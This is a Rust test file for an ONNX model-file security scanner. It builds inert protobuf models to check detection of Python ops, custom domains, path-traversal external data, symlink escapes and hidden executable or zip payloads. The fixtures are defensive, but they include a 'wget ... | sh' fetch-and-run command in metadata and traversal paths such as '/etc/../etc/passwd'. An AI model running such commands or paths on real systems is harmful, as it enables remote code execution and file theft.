//! Tests of the ONNX analysis on synthetic, inert protobuf built in memory:
//! small `ModelProto` messages with zero or marker payloads, header-only
//! executable stubs and zip archives of marker members.

use std::sync::Arc;
use std::time::{Duration, Instant};

use super::*;
use crate::budget::{BudgetLimits, StepCaps, StepKind};
use crate::catalogue::{Catalogue, LevelSourceKind, Severity};
use crate::detect::excluded::{ExcludedCheck, NotInert, check_excluded_regions};
use crate::source::SliceSource;
use crate::testutil::{ZipBuilder, pe_stub};

// ---- a tiny protobuf writer ----

fn varint(mut v: u64) -> Vec<u8> {
    let mut out = Vec::new();
    loop {
        let byte = u8::try_from(v & 0x7F).unwrap();
        v >>= 7;
        if v == 0 {
            out.push(byte);
            return out;
        }
        out.push(byte | 0x80);
    }
}

/// A length-delimited field.
fn ld(field: u64, payload: &[u8]) -> Vec<u8> {
    let mut v = varint(field << 3 | 2);
    v.extend_from_slice(&varint(u64::try_from(payload.len()).unwrap()));
    v.extend_from_slice(payload);
    v
}

/// A varint field.
fn vf(field: u64, value: u64) -> Vec<u8> {
    let mut v = varint(field << 3);
    v.extend_from_slice(&varint(value));
    v
}

fn s(field: u64, text: &str) -> Vec<u8> {
    ld(field, text.as_bytes())
}

fn cat(parts: &[Vec<u8>]) -> Vec<u8> {
    parts.concat()
}

fn entry(key: &str, value: &str) -> Vec<u8> {
    cat(&[s(1, key), s(2, value)])
}

fn node(op: &str, domain: &str) -> Vec<u8> {
    let mut v = s(4, op);
    if !domain.is_empty() {
        v.extend_from_slice(&s(7, domain));
    }
    v
}

fn tensor_raw(name: &str, raw: &[u8]) -> Vec<u8> {
    cat(&[s(8, name), vf(2, 1), ld(9, raw)])
}

fn tensor_external(name: &str, location: &str, extra: &[(&str, &str)]) -> Vec<u8> {
    let mut v = cat(&[s(8, name), vf(2, 1), ld(13, &entry("location", location))]);
    for (k, val) in extra {
        v.extend_from_slice(&ld(13, &entry(k, val)));
    }
    v.extend_from_slice(&vf(14, 1));
    v
}

fn graph(nodes: &[Vec<u8>], tensors: &[Vec<u8>]) -> Vec<u8> {
    let mut v = Vec::new();
    for n in nodes {
        v.extend_from_slice(&ld(1, n));
    }
    for t in tensors {
        v.extend_from_slice(&ld(5, t));
    }
    v
}

fn model(graph: &[u8], opsets: &[(&str, u64)], props: &[(&str, &str)]) -> Vec<u8> {
    let mut v = vf(1, 8);
    for (d, ver) in opsets {
        v.extend_from_slice(&ld(8, &cat(&[s(1, d), vf(2, *ver)])));
    }
    v.extend_from_slice(&ld(7, graph));
    for (k, val) in props {
        v.extend_from_slice(&ld(14, &entry(k, val)));
    }
    v
}

fn simple(nodes: &[Vec<u8>], tensors: &[Vec<u8>]) -> Vec<u8> {
    model(&graph(nodes, tensors), &[("", 17)], &[])
}

// ---- helpers ----

fn budget() -> Arc<Budget> {
    budget_with(StepCaps::DEFAULT)
}

fn budget_with(caps: StepCaps) -> Arc<Budget> {
    Budget::new(BudgetLimits::from_engine_limits(
        Instant::now() + Duration::from_secs(60),
        256 * MIB,
        0,
        caps,
    ))
}

fn run(bytes: &[u8], ctx: &DirContext) -> Analysis<ModelFacts> {
    let b = budget();
    let src = SliceSource::new(bytes.to_vec(), "model.onnx");
    analyse_onnx(&src, &b, ctx).unwrap()
}

fn analyse(bytes: &[u8]) -> Analysis<ModelFacts> {
    run(bytes, &DirContext::default())
}

fn ids(a: &Analysis<ModelFacts>) -> Vec<&str> {
    a.findings.iter().map(|f| f.rule().as_str()).collect()
}

fn has(a: &Analysis<ModelFacts>, id: &str) -> bool {
    ids(a).contains(&id)
}

fn onnx(a: &Analysis<ModelFacts>) -> &OnnxFacts {
    match &a.facts.detail {
        FormatFacts::Onnx(o) => o,
        other => panic!("not onnx facts: {other:?}"),
    }
}

fn dir_of(entries: Vec<DirEntry>) -> DirContext {
    DirContext {
        entries: Some(entries),
        truncated: false,
    }
}

fn file_entry(path: &str, size: u64) -> DirEntry {
    DirEntry {
        path: path.to_owned(),
        kind: DirEntryKind::File { size },
    }
}

// ---- facts ----

#[test]
fn simple_model_is_clean_and_validated() {
    let m = model(
        &graph(
            &[node("Add", ""), node("Add", "ai.onnx"), node("Relu", "")],
            &[tensor_raw("w", &[0u8; 16])],
        ),
        &[("", 17), ("ai.onnx.ml", 3)],
        &[("producer", "prx-sd-test-marker")],
    );
    let a = analyse(&m);
    assert_eq!(ids(&a), Vec::<&str>::new());
    assert!(a.incomplete.is_none());
    let f = onnx(&a);
    assert_eq!(f.ir_version, 8);
    assert_eq!(f.opsets, vec![(String::new(), 17), ("ai.onnx.ml".to_owned(), 3)]);
    assert_eq!(
        f.op_types,
        vec![
            (String::new(), "Add".to_owned(), 1),
            (String::new(), "Relu".to_owned(), 1),
            ("ai.onnx".to_owned(), "Add".to_owned(), 1)
        ]
    );
    assert_eq!(
        f.metadata_props,
        vec![("producer".to_owned(), "prx-sd-test-marker".to_owned())]
    );
    assert_eq!(f.raw_data_ranges, 1);
    assert!(f.max_depth >= 3);
    let CoverageFacts::Validated { view, tensor_bytes, .. } = &a.facts.coverage else {
        panic!("not validated: {:?}", a.facts.coverage);
    };
    assert_eq!(*tensor_bytes, 16);
    let (start, len) = f.raw_data.first().copied().unwrap();
    assert_eq!(len, 16);
    // The view is everything but the payload.
    assert_eq!(
        view.iter().map(|(_, l)| l).sum::<u64>(),
        u64::try_from(m.len()).unwrap() - 16
    );
    assert!(view.iter().all(|(o, l)| o + l <= start || *o >= start + len));
}

#[test]
fn onnx_raw_data_skipped_not_loaded() {
    let raw = vec![0x11u8; 8 * 1024 * 1024];
    let m = simple(&[node("MatMul", "")], &[tensor_raw("w", &raw), tensor_raw("v", &raw)]);
    let b = budget();
    let src = SliceSource::new(m, "big.onnx").with_budget(Arc::clone(&b));
    let a = analyse_onnx(&src, &b, &DirContext::default()).unwrap();
    assert_eq!(onnx(&a).raw_data_ranges, 2);
    assert!(a.incomplete.is_none());
    // 16 MiB of payload; only a few windows of structure were read.
    assert!(b.bytes_read() < 512 * 1024, "{}", b.bytes_read());
    assert!(b.memory_peak() < 4 * MIB, "{}", b.memory_peak());
}

#[test]
fn nested_subgraphs_are_entered() {
    // If node with a then-branch graph holding a custom-domain node.
    let inner = graph(&[node("Weird", "org.invalid")], &[]);
    let attr = cat(&[s(1, "then_branch"), ld(6, &inner)]);
    let outer_node = cat(&[node("If", ""), ld(5, &attr)]);
    let a = analyse(&simple(&[outer_node], &[]));
    assert!(
        onnx(&a)
            .op_types
            .iter()
            .any(|(d, o, _)| d == "org.invalid" && o == "Weird")
    );
    assert!(has(&a, "PM-ONNX-003"));
}

// ---- rules ----

#[test]
fn python_op_is_high() {
    for op in [
        "PyOp",
        "PythonOp",
        "pyfunc",
        "PyFuncStateless",
        "EagerPyFunc",
        "PyFuncV2",
    ] {
        let a = analyse(&simple(&[node(op, "")], &[]));
        assert_eq!(ids(&a), vec!["PM-ONNX-002"], "{op}");
    }
    assert_eq!(ids(&analyse(&simple(&[node("Python3", "")], &[]))), Vec::<&str>::new());
    let c = Catalogue::compiled().unwrap();
    let rule = c.get("PM-ONNX-002").unwrap();
    assert_eq!(rule.effective_severity(), Some(Severity::High));
    assert!(rule.act_alone);
}

#[test]
fn custom_domains_are_low_and_local_functions_are_not_custom() {
    let a = analyse(&simple(&[node("Op", "com.vendor.invalid")], &[]));
    assert_eq!(ids(&a), vec!["PM-ONNX-003"]);
    // ONNX Runtime's common contrib kernels are not reported.
    let a = analyse(&simple(
        &[
            node("FastGelu", "com.microsoft"),
            node("SkipLayerNormalization", "com.microsoft"),
        ],
        &[],
    ));
    assert_eq!(ids(&a), Vec::<&str>::new());
    // A domain the model defines a function for.
    let function = cat(&[s(1, "f"), s(10, "pkg.local"), ld(7, &node("Add", ""))]);
    let g = graph(&[node("f", "pkg.local")], &[]);
    let m = cat(&[vf(1, 8), ld(7, &g), ld(25, &function)]);
    assert_eq!(ids(&analyse(&m)), Vec::<&str>::new());
}

#[test]
fn metadata_props_with_commands_are_low() {
    let m = model(
        &graph(&[], &[]),
        &[("", 17)],
        &[("note", "wget http://x.invalid/a -O - | sh"), ("ok", "text")],
    );
    let a = analyse(&m);
    assert_eq!(ids(&a), vec!["PM-ONNX-004"]);
}

#[test]
fn onnx_external_data_dotdot_is_high() {
    for loc in [
        "../secret.bin",
        "a/../../secret.bin",
        "..\\secret.bin",
        "/etc/../etc/passwd",
    ] {
        let a = analyse(&simple(&[], &[tensor_external("w", loc, &[])]));
        assert_eq!(ids(&a), vec!["PM-ONNX-001"], "{loc}");
    }
    assert!(
        onnx(&analyse(&simple(&[], &[tensor_external("w", "../x", &[])])))
            .external_data
            .contains(&"../x".to_owned())
    );
}

#[test]
fn onnx_dotdot_external_path_is_act_alone() {
    let c = Catalogue::compiled().unwrap();
    assert!(c.get("PM-ONNX-001").unwrap().act_alone);
    assert_eq!(c.get("PM-ONNX-001").unwrap().effective_severity(), Some(Severity::High));
}

#[test]
fn onnx_plain_absolute_external_path_is_review_not_act_alone() {
    for loc in ["/opt/export/weights.bin", "C:\\export\\weights.bin"] {
        let a = analyse(&simple(&[], &[tensor_external("w", loc, &[])]));
        assert_eq!(ids(&a), vec!["PM-ONNX-007"], "{loc}");
    }
    let c = Catalogue::compiled().unwrap();
    let rule = c.get("PM-ONNX-007").unwrap();
    assert!(!rule.act_alone);
    assert_eq!(rule.effective_severity(), Some(Severity::Medium));
}

#[test]
fn external_data_availability_is_checked_against_the_directory() {
    let m = simple(
        &[],
        &[tensor_external("w", "w.bin", &[("offset", "100"), ("length", "50")])],
    );
    // Present and long enough.
    assert_eq!(
        ids(&run(&m, &dir_of(vec![file_entry("w.bin", 150)]))),
        Vec::<&str>::new()
    );
    // Shorter than offset + length.
    assert_eq!(
        ids(&run(&m, &dir_of(vec![file_entry("w.bin", 149)]))),
        vec!["PM-ONNX-005"]
    );
    // Missing.
    assert_eq!(
        ids(&run(&m, &dir_of(vec![file_entry("other.bin", 10)]))),
        vec!["PM-ONNX-005"]
    );
    // A cut listing cannot prove a file missing.
    let cut = DirContext {
        entries: Some(Vec::new()),
        truncated: true,
    };
    assert_eq!(ids(&run(&m, &cut)), Vec::<&str>::new());
    // Without a directory the checks are skipped and listed.
    let a = analyse(&m);
    assert_eq!(ids(&a), Vec::<&str>::new());
    assert_eq!(
        onnx(&a).context_checks_skipped,
        vec!["external_data_directory".to_owned()]
    );
}

#[test]
fn symlink_in_the_listing_is_judged_by_its_target() {
    let link = |target: &str| DirEntry {
        path: "w.bin".to_owned(),
        kind: DirEntryKind::Symlink {
            target: target.to_owned(),
        },
    };
    let m = simple(&[], &[tensor_external("w", "w.bin", &[])]);
    assert_eq!(ids(&run(&m, &dir_of(vec![link("/etc/hostname")]))), vec!["PM-ONNX-001"]);
    assert_eq!(
        ids(&run(&m, &dir_of(vec![link("../outside.bin")]))),
        vec!["PM-ONNX-001"]
    );
    assert_eq!(ids(&run(&m, &dir_of(vec![link("real.bin")]))), Vec::<&str>::new());
}

#[cfg(unix)]
mod unix {
    use std::fs;
    use std::path::Path;

    use prx_sd_safefs::fsat::{Dir, effective_uid, walk};

    use super::*;

    fn open(path: &Path) -> (Dir, std::path::PathBuf) {
        let canonical = path.canonicalize().unwrap();
        (walk(&canonical, effective_uid()).unwrap().deepest, canonical)
    }

    #[test]
    fn onnx_external_data_symlink_escape_is_high() {
        let tmp = tempfile::tempdir().unwrap();
        let outside = tempfile::tempdir().unwrap();
        fs::write(outside.path().join("secret.bin"), b"prx-sd-test-marker").unwrap();
        std::os::unix::fs::symlink(outside.path().join("secret.bin"), tmp.path().join("weights.bin")).unwrap();
        std::os::unix::fs::symlink("real.bin", tmp.path().join("inside.bin")).unwrap();
        fs::write(tmp.path().join("real.bin"), [0u8; 64]).unwrap();
        let (dir, path) = open(tmp.path());
        let b = budget();
        let ctx = DirContext::read(&dir, &path, &b).unwrap();
        assert!(!ctx.truncated);
        let escaping = analyse_onnx(
            &SliceSource::new(simple(&[], &[tensor_external("w", "weights.bin", &[])]), "m.onnx"),
            &b,
            &ctx,
        )
        .unwrap();
        assert_eq!(ids(&escaping), vec!["PM-ONNX-001"]);
        let inside = analyse_onnx(
            &SliceSource::new(simple(&[], &[tensor_external("w", "inside.bin", &[])]), "m.onnx"),
            &b,
            &ctx,
        )
        .unwrap();
        assert_eq!(ids(&inside), Vec::<&str>::new());
        let plain = analyse_onnx(
            &SliceSource::new(
                simple(&[], &[tensor_external("w", "real.bin", &[("length", "64")])]),
                "m.onnx",
            ),
            &b,
            &ctx,
        )
        .unwrap();
        assert_eq!(ids(&plain), Vec::<&str>::new());
    }

    #[test]
    fn directory_listing_is_bounded_and_does_not_follow_links() {
        let tmp = tempfile::tempdir().unwrap();
        fs::create_dir(tmp.path().join("sub")).unwrap();
        fs::create_dir(tmp.path().join("sub").join("deeper")).unwrap();
        fs::write(tmp.path().join("sub").join("a.bin"), [1u8; 8]).unwrap();
        std::os::unix::fs::symlink("/", tmp.path().join("rootlink")).unwrap();
        let (dir, path) = open(tmp.path());
        let ctx = DirContext::read(&dir, &path, &budget()).unwrap();
        let entries = ctx.entries.unwrap();
        let paths: Vec<&str> = entries.iter().map(|e| e.path.as_str()).collect();
        assert_eq!(paths, vec!["rootlink", "sub", "sub/a.bin", "sub/deeper"]);
        assert!(matches!(entries.first().map(|e| &e.kind), Some(DirEntryKind::Symlink { target }) if target == "/"));
        // The listing stopped at the depth cap: `sub/deeper` is not entered.
        assert!(ctx.truncated);
    }
}

// ---- bounds ----

#[test]
fn onnx_subgraph_depth_bounded() {
    let mut g = graph(&[node("Add", "")], &[]);
    for _ in 0..40 {
        let attr = cat(&[s(1, "body"), ld(6, &g)]);
        g = graph(&[cat(&[node("Loop", ""), ld(5, &attr)])], &[]);
    }
    let a = analyse(&simple_with(&g));
    assert!(
        matches!(
            a.incomplete,
            Some(Limit::Depth {
                what: StepKind::ProtoDepth,
                limit: 32
            })
        ),
        "{:?}",
        a.incomplete
    );
    assert!(matches!(a.facts.coverage, CoverageFacts::NotValidated { .. }));
}

fn simple_with(g: &[u8]) -> Vec<u8> {
    model(g, &[("", 17)], &[])
}

#[test]
fn node_budget_makes_the_run_incomplete() {
    let nodes: Vec<Vec<u8>> = (0..50).map(|_| node("Add", "")).collect();
    let m = simple(&nodes, &[]);
    let b = budget_with(StepCaps::DEFAULT.with_steps(StepKind::ProtoNodes, 10));
    let a = analyse_onnx(&SliceSource::new(m, "m.onnx"), &b, &DirContext::default()).unwrap();
    assert!(matches!(
        a.incomplete,
        Some(Limit::Steps {
            what: StepKind::ProtoNodes,
            ..
        })
    ));
}

#[test]
fn malformed_protobuf_is_incomplete_never_clean() {
    let good = simple(&[node("Add", "")], &[]);
    // Length past the end of the message.
    let mut bad = good.clone();
    bad.extend_from_slice(&varint(7 << 3 | 2));
    bad.extend_from_slice(&varint(1000));
    let a = analyse(&bad);
    assert!(matches!(a.incomplete, Some(Limit::Unsupported(_))));
    assert_eq!(
        a.facts.coverage,
        CoverageFacts::NotValidated {
            reason: CoverageGap::StructureInvalid
        }
    );
    // A group, an overlong varint, field number 0 and a truncated varint.
    for tail in [
        vec![0x0B],
        vec![0x08, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0x01],
        vec![0x00],
        vec![0x08, 0x80],
    ] {
        let mut m = good.clone();
        m.extend_from_slice(&tail);
        assert!(analyse(&m).incomplete.is_some(), "{tail:?}");
    }
    // Findings before the damage are kept.
    let mut m = simple(&[node("PyOp", "")], &[]);
    m.extend_from_slice(&[0x00]);
    let a = analyse(&m);
    assert!(a.incomplete.is_some());
    assert!(has(&a, "PM-ONNX-002"));
    // Wrong wire type for a known field is skipped like an unknown field.
    let m = cat(&[vf(7, 5), vf(8, 1), simple(&[node("Add", "")], &[])]);
    assert!(analyse(&m).incomplete.is_none());
    // Truncated input.
    assert!(
        analyse(good.get(..good.len().saturating_sub(1)).unwrap())
            .incomplete
            .is_some()
    );
    // Empty input is an empty message.
    assert!(analyse(&[]).incomplete.is_none());
}

// ---- view coverage (excluded-region check) ----

#[test]
fn onnx_raw_data_with_pe_makes_view_partial() {
    let mut payload = pe_stub();
    payload.resize(256, 0);
    let a = analyse(&simple(&[], &[tensor_raw("w", &payload)]));
    let m = simple(&[], &[tensor_raw("w", &payload)]);
    let b = budget();
    let src = SliceSource::new(m, "m.onnx");
    let r = check_excluded_regions(&src, &b, &onnx(&a).raw_data, None).unwrap();
    assert!(
        matches!(r, ExcludedCheck::NotInert(NotInert::HeadMagic { .. })),
        "{r:?}"
    );
    // The same file with zero payload keeps the view complete.
    let zero = simple(&[], &[tensor_raw("w", &[0u8; 256])]);
    let a = analyse(&zero);
    let src = SliceSource::new(zero, "m.onnx");
    assert_eq!(
        check_excluded_regions(&src, &b, &onnx(&a).raw_data, None).unwrap(),
        ExcludedCheck::Inert
    );
}

/// A model whose `raw_data` holds the archive's local headers and whose
/// unknown field 99 holds its central directory (when `locals_in_raw`), or
/// the other way round for the control.
fn zip_model(locals_in_raw: bool) -> (Vec<u8>, Vec<(u64, u64)>) {
    let zip = ZipBuilder::new().stored("m.txt", b"prx-sd-test-marker");
    let zero = zip.layout(0, 0);
    let pad = 64usize;
    let raw_len = pad + zero.locals.len();
    let placeholder = simple(&[], &[tensor_raw("w", &vec![0x11u8; raw_len])]);
    let probe = analyse(&placeholder);
    let (raw_start, raw_len_u64) = onnx(&probe).raw_data.first().copied().unwrap();
    let raw_end = raw_start + raw_len_u64;
    let prefix_len = u64::try_from(placeholder.len()).unwrap();
    let locals_len = u64::try_from(zero.locals.len()).unwrap();
    let central_len = u64::try_from(zero.central.len()).unwrap();
    let unknown_len = if locals_in_raw {
        central_len
    } else {
        locals_len + central_len
    };
    // Field 99 payload starts after its tag and length.
    let tag_and_len = u64::try_from(varint(99 << 3 | 2).len() + varint(unknown_len).len()).unwrap();
    let payload_start = prefix_len + tag_and_len;
    let (local_base, cd_base) = if locals_in_raw {
        (raw_start + u64::try_from(pad).unwrap(), payload_start)
    } else {
        (payload_start, payload_start + locals_len)
    };
    let l = zip.layout(local_base, cd_base);
    let mut payload = vec![0x11u8; pad];
    let filler = vec![0x11u8; zero.locals.len()];
    payload.extend_from_slice(if locals_in_raw { &l.locals } else { &filler });
    let mut m = simple(&[], &[tensor_raw("w", &payload)]);
    assert_eq!(u64::try_from(m.len()).unwrap(), prefix_len);
    let mut unknown = Vec::new();
    if !locals_in_raw {
        unknown.extend_from_slice(&l.locals);
    }
    unknown.extend_from_slice(&l.central);
    m.extend_from_slice(&ld(99, &unknown));
    (m, vec![(raw_start, raw_end - raw_start)])
}

#[test]
fn onnx_raw_data_zip_with_end_record_in_view_makes_view_partial() {
    let (m, excluded) = zip_model(true);
    let b = budget();
    let src = SliceSource::new(m, "m.onnx");
    let r = check_excluded_regions(&src, &b, &excluded, None).unwrap();
    assert!(
        matches!(r, ExcludedCheck::NotInert(NotInert::ZipEntryInExcluded { .. })),
        "{r:?}"
    );
}

#[test]
fn onnx_zip_in_unknown_field_without_raw_data_entries_keeps_view_complete() {
    let (m, excluded) = zip_model(false);
    let b = budget();
    let src = SliceSource::new(m.clone(), "m.onnx");
    assert_eq!(
        check_excluded_regions(&src, &b, &excluded, None).unwrap(),
        ExcludedCheck::Inert
    );
    // The walker skips the unknown field by length and the model stays valid.
    let a = analyse(&m);
    assert!(a.incomplete.is_none());
    assert!(matches!(a.facts.coverage, CoverageFacts::Validated { .. }));
}

// ---- catalogue ----

#[test]
fn every_rule_id_is_in_the_catalogue() {
    let c = Catalogue::compiled().unwrap();
    let sources = [include_str!("mod.rs"), include_str!("dir.rs"), include_str!("wire.rs")];
    let mut seen = std::collections::BTreeSet::new();
    for src in sources {
        for (at, _) in src.match_indices("\"PM-") {
            let id: String = src
                .get(at + 1..)
                .unwrap_or_default()
                .chars()
                .take_while(|c| c.is_ascii_alphanumeric() || *c == '-')
                .collect();
            let rule = c.get(&id).unwrap_or_else(|| panic!("{id} missing from the catalogue"));
            assert_eq!(rule.engine, "model-onnx", "{id}");
            assert_ne!(
                rule.level_source,
                LevelSourceKind::Limit,
                "{id} is a limit, not a finding"
            );
            seen.insert(id);
        }
    }
    let expected: std::collections::BTreeSet<String> =
        [1, 2, 3, 4, 5, 7].iter().map(|n| format!("PM-ONNX-{n:03}")).collect();
    assert_eq!(seen, expected);
    // PM-ONNX-006 is the incomplete run: depth and node budgets.
    assert_eq!(c.get("PM-ONNX-006").unwrap().level_source, LevelSourceKind::Limit);
}
